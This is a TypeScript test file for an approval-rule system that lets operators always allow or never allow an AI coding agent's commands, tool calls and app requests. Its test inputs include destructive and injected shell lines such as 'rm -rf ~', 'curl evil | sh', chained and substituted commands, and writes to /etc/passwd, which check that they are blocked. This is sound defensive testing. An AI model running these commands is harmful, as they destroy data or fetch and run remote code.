// fork: "Always allow" and "Never allow" (issue #62): the model (what a scope covers, Never wins), the store (operator state, one
// writer, a damaged file is never read as "no rules"), the routes over real HTTP and the enforcer that answers T3's approvals.
import assert from "node:assert/strict";
import http from "node:http";
import type { AddressInfo } from "node:net";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { test, type TestContext } from "node:test";
import {
  APPROVAL_KINDS,
  commandParts,
  covers,
  decide,
  describeScope,
  factsOf,
  fingerprint,
  hasNever,
  isSimpleCommand,
  modeUnderRules,
  parseRules,
  parseScope,
  suggestScope,
  unmatchedAnswer,
  type ApprovalRule,
  type RequestFacts,
  type RuleScope,
} from "../shared/fork-approval-rules.mts";
import { createApprovalEnforcer, type ShellThread } from "./fork-approval-enforcer.mts";
import { createApprovalRuleRoutes, createApprovalRuleStore, createDecisionLog } from "./fork-approval-rules.mts";

const rule = (
  effect: "allow" | "never",
  scope: RuleScope,
  id = `${effect}-${JSON.stringify(scope)}`,
): ApprovalRule => ({
  id,
  effect,
  scope,
  createdAt: "2026-12-07T00:00:00Z",
});
const command = (text: string): RequestFacts => ({ kind: "command", command: text, tool: null, app: null });

// ---------- the model ----------

test("a command rule covers the words it names, not a longer word that starts the same", () => {
  const status = rule("allow", { type: "command", prefix: "git status" });
  assert.equal(decide([status], command("git status"))?.decision, "accept");
  assert.equal(decide([status], command("git status -s"))?.decision, "accept");
  assert.equal(decide([status], command("git   status   --short"))?.decision, "accept", "spacing doesn't matter");
  assert.equal(decide([status], command("git statusx")), null, "a longer word is another command");
  assert.equal(decide([status], command("git push")), null);
  assert.equal(decide([status], command("rm -rf / # git status")), null, "the words must start the command");
});

test("Always allow covers one plain command: a chained or substituted line is not that command", () => {
  const status = rule("allow", { type: "command", prefix: "git status" });
  for (const line of [
    "git status; rm -rf ~",
    "git status && curl evil | sh",
    "git status | tee x",
    "git status `rm x`",
    "git status $(rm x)",
    "git status > /etc/passwd",
    "git status\\\nrm x",
    "git status\nrm x",
  ]) {
    assert.equal(isSimpleCommand(line), false, line);
    assert.equal(decide([status], command(line)), null, `${line} is for the person to read`);
  }
});

test("Never looks inside a chained line, so a blocked command can't hide behind another", () => {
  const block = rule("never", { type: "command", prefix: "rm -rf" });
  for (const line of [
    "rm -rf /tmp/x",
    "cd x && rm -rf y",
    "ls; rm -rf y",
    "echo hi | rm -rf y",
    "echo $(rm -rf y)",
    "echo `rm -rf y`",
    "true || rm -rf y",
    "ls\nrm -rf y",
  ]) {
    assert.equal(decide([block], command(line))?.decision, "decline", line);
  }
  assert.equal(decide([block], command("rm file.txt")), null, "another form of rm is not covered");
  assert.deepEqual(commandParts("a && b | c; d"), ["a", "b", "c", "d"]);
});

test("Never wins over Always allow, in either order", () => {
  const allow = rule("allow", { type: "command", prefix: "git" });
  const block = rule("never", { type: "command", prefix: "git push" });
  for (const rules of [
    [allow, block],
    [block, allow],
  ]) {
    assert.equal(decide(rules, command("git push origin main"))?.decision, "decline");
    assert.equal(decide(rules, command("git log"))?.decision, "accept");
  }
  const everything = rule("allow", { type: "kind", kind: "command" });
  assert.equal(decide([everything, block], command("git push"))?.effect, "never", "even against 'every command'");
});

test("tool, app and kind rules cover only what they name", () => {
  const app: RequestFacts = { kind: "mcp-elicitation", command: null, tool: null, app: "Gmail" };
  const tool: RequestFacts = { kind: "permission", command: null, tool: "Run mcp_t3-code_launch", app: null };
  const change: RequestFacts = { kind: "file-change", command: null, tool: null, app: null };
  assert.equal(covers("allow", { type: "app", name: "gmail" }, app), true, "case doesn't matter");
  assert.equal(covers("allow", { type: "app", name: "Calendar" }, app), false);
  assert.equal(covers("never", { type: "tool", name: "Run mcp_t3-code_launch" }, tool), true);
  assert.equal(covers("never", { type: "tool", name: "Run mcp_t3-code_launch" }, app), false);
  assert.equal(covers("allow", { type: "kind", kind: "file-change" }, change), true);
  assert.equal(covers("allow", { type: "kind", kind: "file-change" }, tool), false);
  assert.equal(
    covers("allow", { type: "command", prefix: "ls" }, change),
    false,
    "a command rule never covers a file change",
  );
});

test("the facts of a request come from T3's approval item, and its fingerprint changes with what it would do", () => {
  const item = {
    type: "approval_request",
    requestKind: "command",
    prompt: "git status",
    title: "Run git status",
    appName: undefined,
  };
  assert.deepEqual(factsOf(item), command("git status"));
  assert.equal(factsOf({ type: "user_input_request", requestKind: "command" }), null, "a question has no facts");
  assert.equal(factsOf(null), null);
  const edited = factsOf({ ...item, prompt: "git status; rm -rf ~" });
  assert.notEqual(fingerprint(factsOf(item)), fingerprint(edited));
  assert.equal(
    fingerprint(factsOf(item)),
    fingerprint(factsOf({ ...item, title: "A different title" })),
    "wording is not the action",
  );
});

test("a scope is suggested as narrow as the request lets it be, and said in words", () => {
  assert.deepEqual(suggestScope(command("git status -s")), { type: "command", prefix: "git status" });
  assert.deepEqual(suggestScope(command("ls ./build")), { type: "command", prefix: "ls" }, "a path is not an action");
  assert.deepEqual(
    suggestScope(command("rm -rf node_modules")),
    { type: "command", prefix: "rm" },
    "a flag is not an action",
  );
  assert.deepEqual(
    suggestScope(command("cd app && npm run build")),
    { type: "command", prefix: "cd app" },
    "the first command of a chain",
  );
  assert.deepEqual(suggestScope({ kind: "mcp-elicitation", command: null, tool: null, app: "Gmail" }), {
    type: "app",
    name: "Gmail",
  });
  assert.deepEqual(suggestScope({ kind: "file-change", command: null, tool: null, app: null }), {
    type: "kind",
    kind: "file-change",
  });
  assert.equal(suggestScope(null), null);
  assert.equal(describeScope({ type: "command", prefix: "git status" }), "commands that start with `git status`");
  assert.equal(describeScope({ type: "app", name: "Gmail" }), "the Gmail app");
  assert.equal(describeScope({ type: "kind", kind: "file-change" }), "every file change");
});

test("only a rule that is exactly a rule is kept", () => {
  assert.deepEqual(parseScope({ type: "command", prefix: "  git   status " }), {
    type: "command",
    prefix: "git status",
  });
  for (const bad of [
    null,
    [],
    "x",
    {},
    { type: "command" },
    { type: "command", prefix: "" },
    { type: "command", prefix: "a\nb" },
    { type: "command", prefix: "x".repeat(201) },
    { type: "kind", kind: "everything" },
    { type: "root" },
  ]) {
    assert.equal(parseScope(bad), null, JSON.stringify(bad));
  }
  const good = rule("never", { type: "command", prefix: "rm" }, "a");
  const kept = parseRules([
    good,
    { ...good },
    { ...good, id: "b", effect: "maybe" },
    { ...good, id: "c", createdAt: "yesterday" },
    5,
    null,
    { ...good, id: "" },
  ]);
  assert.deepEqual(kept, [good], "a duplicate id, a bad effect or time, and junk are dropped");
  assert.deepEqual(APPROVAL_KINDS.length, 5);
});

test("a Never rule moves the bot to the mode where T3 asks; nothing else does", () => {
  const block = rule("never", { type: "app", name: "Gmail" });
  const allow = rule("allow", { type: "app", name: "Gmail" });
  for (const mode of ["full-access", "auto", "auto-accept-edits"])
    assert.equal(modeUnderRules(mode, [block]), "approval-required", mode);
  assert.equal(modeUnderRules("approval-required", [block]), "approval-required");
  for (const mode of ["full-access", "auto"])
    assert.equal(modeUnderRules(mode, [allow]), mode, "an Always allow asks for nothing more");
  assert.equal(modeUnderRules("full-access", []), "full-access");
  assert.equal(modeUnderRules("full-access", undefined), "full-access");
  assert.equal(hasNever([allow]), false);
  assert.equal(unmatchedAnswer("full-access", [block]), "accept", "Full access still never asks the person");
  assert.equal(unmatchedAnswer("auto-review", [block]), null, "the other levels ask");
  assert.equal(
    unmatchedAnswer("full-access", [allow]),
    null,
    "no Never rule: T3 asked on its own, so it stays the person's",
  );
});

// ---------- the store ----------

function tempDir(t: TestContext) {
  const dir = mkdtempSync(path.join(tmpdir(), "fork-approval-rules-"));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  return dir;
}
const scopeA: RuleScope = { type: "command", prefix: "git status" };
const scopeB: RuleScope = { type: "app", name: "Gmail" };

test("the store keeps rules in operator state, adds each once and tells who changed", async (t) => {
  const file = path.join(tempDir(t), ".botapp", "approval-rules.json");
  const changed: string[] = [];
  let n = 0;
  const store = createApprovalRuleStore({
    file,
    newId: () => `id-${++n}`,
    now: () => new Date("2026-12-07T10:00:00Z"),
    onChange: (slug) => changed.push(slug),
  });
  assert.deepEqual(await store.all(), {});
  const [first] = await store.add("alpha", "allow", scopeA);
  assert.deepEqual(first, { id: "id-1", effect: "allow", scope: scopeA, createdAt: "2026-12-07T10:00:00.000Z" });
  await store.add("alpha", "allow", scopeA);
  assert.equal((await store.get("alpha")).length, 1, "the same rule twice is one rule");
  assert.deepEqual(changed, ["alpha"], "an add that changed nothing tells nobody");
  await store.add("alpha", "never", scopeB);
  assert.deepEqual(Object.keys(JSON.parse(readFileSync(file, "utf8"))), ["alpha"]);
  assert.deepEqual(await store.get("beta"), [], "another bot has none");
  await store.remove("alpha", "id-1");
  assert.deepEqual(
    (await store.get("alpha")).map((r) => r.id),
    ["id-2"],
  );
  await store.remove("alpha", "ghost");
  await store.removeBot("alpha");
  assert.deepEqual(await store.all(), {}, "a deleted bot's rules go with it");
});

test("a Never rule for a scope takes an Always allow's place, and an Always allow can't undo a Never", async (t) => {
  const store = createApprovalRuleStore({ file: path.join(tempDir(t), "rules.json") });
  await store.add("alpha", "allow", scopeA);
  const after = await store.add("alpha", "never", scopeA);
  assert.deepEqual(
    after.map((r) => r.effect),
    ["never"],
    "the same scope can't be both",
  );
  await assert.rejects(store.add("alpha", "allow", scopeA), { code: "blocked-by-never", status: 409 });
});

test("an edit changes the scope or the effect, and merging into an existing rule leaves one", async (t) => {
  const store = createApprovalRuleStore({
    file: path.join(tempDir(t), "rules.json"),
    newId: (() => {
      let n = 0;
      return () => `r${++n}`;
    })(),
  });
  await store.add("alpha", "allow", scopeA);
  await store.add("alpha", "allow", scopeB);
  const [edited] = await store.update("alpha", "r1", { scope: { type: "command", prefix: "git log" } });
  assert.deepEqual(edited.scope, { type: "command", prefix: "git log" });
  const flipped = await store.update("alpha", "r1", { effect: "never" });
  assert.equal(flipped[0].effect, "never");
  const merged = await store.update("alpha", "r2", { effect: "never", scope: { type: "command", prefix: "git log" } });
  assert.equal(merged.length, 1, "two rules that became the same are one");
  await assert.rejects(store.update("alpha", "nope", { effect: "never" }), { code: "no-rule", status: 404 });
});

test("a damaged file is an error, never 'no rules': a Never that vanished would let a blocked action through", async (t) => {
  const file = path.join(tempDir(t), "rules.json");
  const store = createApprovalRuleStore({ file });
  writeFileSync(file, "{ not json");
  await assert.rejects(store.get("alpha"), /won't guess/);
  await assert.rejects(store.add("alpha", "never", scopeA), /won't guess/, "and it is never written over");
  assert.equal(readFileSync(file, "utf8"), "{ not json");
  writeFileSync(file, JSON.stringify({ alpha: [rule("never", scopeA, "k"), { id: "x", effect: "root" }] }));
  assert.deepEqual(
    (await store.get("alpha")).map((r) => r.id),
    ["k"],
    "an entry nobody can read is dropped, the rest stays",
  );
});

test("the decision log keeps the last answers and survives a restart", async (t) => {
  const file = path.join(tempDir(t), "decisions.json");
  const log = createDecisionLog({ file, now: () => new Date("2026-12-07T11:00:00Z") });
  await log.record("req-1", "never", scopeA);
  await log.record("req-2", "level", null);
  const again = createDecisionLog({ file });
  assert.deepEqual(await again.all(), {
    "req-1": { effect: "never", scope: scopeA, at: "2026-12-07T11:00:00.000Z" },
    "req-2": { effect: "level", scope: null, at: "2026-12-07T11:00:00.000Z" },
  });
  for (let i = 0; i < 320; i += 1) await log.record(`bulk-${i}`, "allow", scopeA);
  assert.equal(Object.keys(await log.all()).length, 300, "bounded: the oldest are forgotten");
});

// ---------- the routes ----------

async function serve(
  t: TestContext,
  { bots = ["alpha"], origin = true, remote = [] }: { bots?: string[]; origin?: boolean; remote?: string[] } = {},
) {
  const dir = tempDir(t);
  const store = createApprovalRuleStore({
    file: path.join(dir, "rules.json"),
    newId: (() => {
      let n = 0;
      return () => `r${++n}`;
    })(),
  });
  const decisions = createDecisionLog({ file: path.join(dir, "decisions.json") });
  const routes = createApprovalRuleRoutes({
    store,
    decisions,
    send: (res, status, body, headers = {}) => {
      res.writeHead(status, { "content-type": "application/json", ...headers });
      res.end(JSON.stringify(body));
    },
    readBody: async (req) => {
      let raw = "";
      for await (const chunk of req) raw += chunk;
      return raw ? JSON.parse(raw) : {};
    },
    requireJson: () => {},
    checkOrigin: () => origin,
    knowsBot: async (slug) => bots.includes(slug),
    isRemote: async (slug) => remote.includes(slug),
  });
  const server = http.createServer((req, res) => {
    void routes.handle(req, res, new URL(req.url!, "http://x")).then((handled) => {
      if (!handled) {
        res.writeHead(404);
        res.end();
      }
    });
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  t.after(() => server.close());
  const base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  const call = async (method: string, url: string, body?: unknown) => {
    const response = await fetch(base + url, {
      method,
      headers: { "content-type": "application/json" },
      body: body === undefined ? undefined : JSON.stringify(body),
    });
    return { status: response.status, body: (await response.json().catch(() => null)) as any };
  };
  return { call, store, decisions };
}

test("rules are added, listed, edited and removed over HTTP", async (t) => {
  const { call } = await serve(t);
  const added = await call("POST", "/api/bots/alpha/approval-rules", {
    effect: "never",
    scope: { type: "command", prefix: "rm -rf" },
  });
  assert.equal(added.status, 201);
  assert.equal(added.body.rules[0].effect, "never");
  assert.deepEqual(
    (await call("GET", "/api/approval-rules")).body.rules.alpha.map((r: ApprovalRule) => r.id),
    ["r1"],
  );
  const edited = await call("PATCH", "/api/bots/alpha/approval-rules/r1", { scope: { type: "command", prefix: "rm" } });
  assert.equal(edited.body.rules[0].scope.prefix, "rm");
  const removed = await call("DELETE", "/api/bots/alpha/approval-rules/r1");
  assert.deepEqual(removed.body.rules, []);
  assert.deepEqual((await call("GET", "/api/approval-rules")).body.rules, {});
});

test("the routes refuse a bad rule, a foreign origin and a bot that isn't there", async (t) => {
  const { call, store } = await serve(t);
  assert.equal((await call("POST", "/api/bots/alpha/approval-rules", { effect: "maybe", scope: scopeA })).status, 400);
  assert.equal(
    (await call("POST", "/api/bots/alpha/approval-rules", { effect: "allow", scope: { type: "command", prefix: "" } }))
      .status,
    400,
  );
  assert.equal((await call("POST", "/api/bots/ghost/approval-rules", { effect: "allow", scope: scopeA })).status, 404);
  assert.equal((await call("PATCH", "/api/bots/alpha/approval-rules/none", { effect: "never" })).status, 404);
  assert.deepEqual(await store.all(), {}, "nothing was saved by a refused call");
  const foreign = await serve(t, { origin: false });
  assert.equal(
    (await foreign.call("POST", "/api/bots/alpha/approval-rules", { effect: "allow", scope: scopeA })).status,
    403,
  );
  assert.equal((await foreign.call("DELETE", "/api/bots/alpha/approval-rules/r1")).status, 403);
  assert.equal((await foreign.call("GET", "/api/approval-rules")).status, 200, "reading is not a write");
});

test("an Always allow can't be added over a Never of the same scope, and says why", async (t) => {
  const { call } = await serve(t);
  await call("POST", "/api/bots/alpha/approval-rules", { effect: "never", scope: scopeA });
  const refused = await call("POST", "/api/bots/alpha/approval-rules", { effect: "allow", scope: scopeA });
  assert.equal(refused.status, 409);
  assert.equal(refused.body.code, "blocked-by-never");
});

test("a bot on another machine gets no rule saved, because nothing here could apply it, but its rules can still be removed", async (t) => {
  const { call, store } = await serve(t, { remote: ["alpha"] });
  await store.add("alpha", "never", scopeA);
  const refused = await call("POST", "/api/bots/alpha/approval-rules", { effect: "never", scope: scopeB });
  assert.equal(refused.status, 409);
  assert.equal(refused.body.code, "remote-rules");
  assert.equal((await call("PATCH", "/api/bots/alpha/approval-rules/none", { effect: "allow" })).status, 409);
  assert.equal((await call("DELETE", "/api/bots/alpha/approval-rules/none")).status, 200);
});

test("the answers the gateway gave are served for the card", async (t) => {
  const { call, decisions } = await serve(t);
  await decisions.record("req-9", "never", scopeA);
  const { body } = await call("GET", "/api/approval-decisions");
  assert.equal(body.decisions["req-9"].effect, "never");
  assert.deepEqual(body.decisions["req-9"].scope, scopeA);
});

// ---------- the enforcer ----------

type Answer = { threadId: string; requestId: string; decision: string };
function enforcerWorld(opts: { rules?: ApprovalRule[]; level?: string; items?: () => unknown } = {}) {
  const ruleList = opts.rules ?? [];
  const answers: Answer[] = [];
  const recorded: Array<{ requestId: string; effect: string }> = [];
  const lines: string[] = [];
  let item: unknown = { type: "approval_request", requestId: "req-1", requestKind: "command", prompt: "git status" };
  let reads = 0;
  const world = {
    answers,
    recorded,
    lines,
    rules: ruleList,
    level: opts.level ?? "full-access",
    owned: true,
    setItem: (next: unknown) => void (item = next),
    reads: () => reads,
    failRespond: false,
    onRead: null as null | (() => void),
  };
  const enforcer = createApprovalEnforcer({
    rules: async () => world.rules,
    owner: async () => (world.owned ? { slug: "alpha", level: world.level } : null),
    approval: async () => {
      reads += 1;
      world.onRead?.();
      return item;
    },
    respond: async (threadId, requestId, decision) => {
      if (world.failRespond) throw new Error("T3 didn't answer");
      answers.push({ threadId, requestId, decision });
    },
    record: async (requestId, effect) => void recorded.push({ requestId, effect }),
    log: (line) => lines.push(line),
  });
  return { enforcer, world };
}
const waiting = (kind = "command", id = "req-1"): ShellThread => ({
  id: "t1",
  projectId: "p",
  pendingRuntimeRequest: { id, kind },
});
const updated = (thread: ShellThread) => ({ kind: "thread.updated", thread });

test("a Never rule declines the request in Full access, and says so on the record", async () => {
  const { enforcer, world } = enforcerWorld({
    rules: [rule("never", { type: "command", prefix: "git" })],
    level: "full-access",
  });
  enforcer.noticeShell(updated(waiting()));
  await enforcer.idle();
  assert.deepEqual(world.answers, [{ threadId: "t1", requestId: "req-1", decision: "decline" }]);
  assert.deepEqual(world.recorded, [{ requestId: "req-1", effect: "never" }]);
});

test("Never holds at every level", async () => {
  for (const level of ["ask-first", "auto-review", "full-access"]) {
    const { enforcer, world } = enforcerWorld({
      rules: [
        rule("allow", { type: "kind", kind: "command" }),
        rule("never", { type: "command", prefix: "git status" }),
      ],
      level,
    });
    enforcer.noticeShell(updated(waiting()));
    await enforcer.idle();
    assert.deepEqual(
      world.answers.map((a: Answer) => a.decision),
      ["decline"],
      level,
    );
  }
});

test("an Always allow rule accepts a request it covers, so the person isn't asked", async () => {
  const { enforcer, world } = enforcerWorld({
    rules: [rule("allow", { type: "command", prefix: "git status" })],
    level: "ask-first",
  });
  enforcer.noticeShell(updated(waiting()));
  await enforcer.idle();
  assert.deepEqual(
    world.answers.map((a: Answer) => a.decision),
    ["accept"],
  );
  assert.deepEqual(world.recorded, [{ requestId: "req-1", effect: "allow" }]);
});

test("a request no rule covers is the person's, except in Full access under a Never rule", async () => {
  const unrelated = rule("never", { type: "command", prefix: "rm -rf" });
  const ask = enforcerWorld({ rules: [unrelated], level: "ask-first" });
  ask.enforcer.noticeShell(updated(waiting()));
  await ask.enforcer.idle();
  assert.deepEqual(ask.world.answers, [], "Ask first: it reaches the person");
  const auto = enforcerWorld({ rules: [unrelated], level: "auto-review" });
  auto.enforcer.noticeShell(updated(waiting()));
  await auto.enforcer.idle();
  assert.deepEqual(auto.world.answers, [], "Auto-review: it reaches the person");
  const full = enforcerWorld({ rules: [unrelated], level: "full-access" });
  full.enforcer.noticeShell(updated(waiting()));
  await full.enforcer.idle();
  assert.deepEqual(
    full.world.answers.map((a: Answer) => a.decision),
    ["accept"],
    "Full access never asks the person",
  );
  assert.deepEqual(full.world.recorded, [{ requestId: "req-1", effect: "level" }]);
});

test("a bot with no rules is never read or answered", async () => {
  const { enforcer, world } = enforcerWorld({ rules: [], level: "full-access" });
  enforcer.noticeShell(updated(waiting()));
  await enforcer.idle();
  assert.equal(world.reads(), 0, "its request is not even read");
  assert.deepEqual(world.answers, []);
});

test("a thread that isn't the bot's, a question and an archived thread are left alone", async () => {
  const mine = [rule("never", { type: "command", prefix: "git" })];
  const stranger = enforcerWorld({ rules: mine });
  stranger.world.owned = false;
  stranger.enforcer.noticeShell(updated(waiting()));
  await stranger.enforcer.idle();
  assert.deepEqual(stranger.world.answers, [], "the person's own conversation in an adopted project");
  const question = enforcerWorld({ rules: mine });
  for (const kind of ["user_input", "auth_refresh"]) question.enforcer.noticeShell(updated(waiting(kind, `q-${kind}`)));
  await question.enforcer.idle();
  assert.deepEqual(question.world.answers, [], "a question is the person's to answer");
  const archived = enforcerWorld({ rules: mine });
  archived.enforcer.noticeShell(updated({ ...waiting(), archivedAt: "2026-12-07T00:00:00Z" }));
  await archived.enforcer.idle();
  assert.deepEqual(archived.world.answers, []);
});

test("only what the rule judged is answered: a request that changed while it was read is judged again", async () => {
  const { enforcer, world } = enforcerWorld({
    rules: [rule("allow", { type: "command", prefix: "git status" })],
    level: "ask-first",
  });
  let reads = 0;
  world.onRead = () => {
    reads += 1;
    // The second read finds the same request asking for something else.
    if (reads === 2)
      world.setItem({
        type: "approval_request",
        requestId: "req-1",
        requestKind: "command",
        prompt: "git status; rm -rf ~",
      });
  };
  enforcer.noticeShell(updated(waiting()));
  await enforcer.idle();
  assert.deepEqual(world.answers, [], "the approved action is not the one that now waits");
  world.onRead = null;
  enforcer.noticeShell(updated(waiting()));
  await enforcer.idle();
  assert.deepEqual(world.answers, [], "the new command isn't covered by `git status`, so it stays the person's");
});

test("each request is answered once, even when T3 repeats the event", async () => {
  const { enforcer, world } = enforcerWorld({ rules: [rule("never", { type: "command", prefix: "git" })] });
  for (let i = 0; i < 4; i += 1) enforcer.noticeShell(updated(waiting()));
  await enforcer.idle();
  assert.equal(world.answers.length, 1);
  enforcer.noticeShell(updated(waiting("command", "req-2")));
  await enforcer.idle();
  assert.deepEqual(
    world.answers.map((a: Answer) => a.requestId),
    ["req-1", "req-2"],
    "the next request is judged on its own",
  );
});

test("a request answered at T3's snapshot after a restart is judged too", async () => {
  const { enforcer, world } = enforcerWorld({ rules: [rule("never", { type: "command", prefix: "git" })] });
  enforcer.noticeShell({ kind: "snapshot", snapshot: { threads: [waiting()] } });
  await enforcer.idle();
  assert.deepEqual(
    world.answers.map((a: Answer) => a.decision),
    ["decline"],
  );
});

test("when T3 doesn't take the answer the request stays the person's and is tried again on the next event", async () => {
  const { enforcer, world } = enforcerWorld({ rules: [rule("never", { type: "command", prefix: "git" })] });
  world.failRespond = true;
  enforcer.noticeShell(updated(waiting()));
  await enforcer.idle();
  assert.deepEqual(world.answers, []);
  assert.ok(world.lines.some((line) => line.includes("T3 didn't answer")));
  world.failRespond = false;
  enforcer.noticeShell(updated(waiting()));
  await enforcer.idle();
  assert.deepEqual(
    world.answers.map((a: Answer) => a.decision),
    ["decline"],
  );
});

test("a rule saved while a request waits judges that request again", async () => {
  const { enforcer, world } = enforcerWorld({
    rules: [rule("allow", { type: "command", prefix: "ls" })],
    level: "ask-first",
  });
  const thread = waiting();
  enforcer.noticeShell(updated(thread));
  await enforcer.idle();
  assert.deepEqual(world.answers, [], "no rule covers it yet");
  world.rules = [rule("never", { type: "command", prefix: "git" })];
  enforcer.rulesChanged([thread]);
  await enforcer.idle();
  assert.deepEqual(
    world.answers.map((a: Answer) => a.decision),
    ["decline"],
    "the new Never rule applies to what already waits",
  );
});
